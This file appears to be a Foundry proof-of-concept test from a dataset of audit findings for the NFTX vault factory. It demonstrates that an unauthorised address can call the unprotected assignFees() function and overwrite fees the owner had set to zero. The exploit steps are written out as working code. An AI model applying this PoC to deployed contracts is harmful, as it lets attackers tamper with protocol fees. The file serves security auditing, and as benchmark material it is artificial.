// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-12-nftx__M15
// Bug: NFTXVaultFactoryUpgradeable.assignFees() is public without access control (missing onlyOwner).
// Test: After owner sets factory fees to 0, an unauthorized attacker calls assignFees() and overwrites all factory fees to non-zero values.
pragma solidity ^0.8.4;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2021-12-nftx/M15_NFTXVaultFactoryUpgradeable.sol";

contract DummyVaultImpl {}

contract NFTXVaultFactoryUpgradeablePoCTest is Test {
    NFTXVaultFactoryUpgradeable factory;
    address attacker = address(0xBAD);

    function setUp() public {
        DummyVaultImpl impl = new DummyVaultImpl();
        factory = new NFTXVaultFactoryUpgradeable();
        factory.__NFTXVaultFactory_init(address(impl), address(0xFEE));
        // Owner sets all factory fees to 0
        factory.setFactoryFees(0, 0, 0, 0, 0);
    }

    function test_assignFees_overwritesZeroFactoryFees() public {
        assertEq(factory.factoryMintFee(), 0);
        assertEq(factory.factoryRandomRedeemFee(), 0);
        assertEq(factory.factoryTargetRedeemFee(), 0);
        assertEq(factory.factoryRandomSwapFee(), 0);
        assertEq(factory.factoryTargetSwapFee(), 0);

        // Unauthorized attacker calls assignFees()
        vm.prank(attacker);
        factory.assignFees();

        assertEq(factory.factoryMintFee(), 0.1 ether);
        assertEq(factory.factoryRandomRedeemFee(), 0.05 ether);
        assertEq(factory.factoryTargetRedeemFee(), 0.1 ether);
        assertEq(factory.factoryRandomSwapFee(), 0.05 ether);
        assertEq(factory.factoryTargetSwapFee(), 0.1 ether);
    }
}
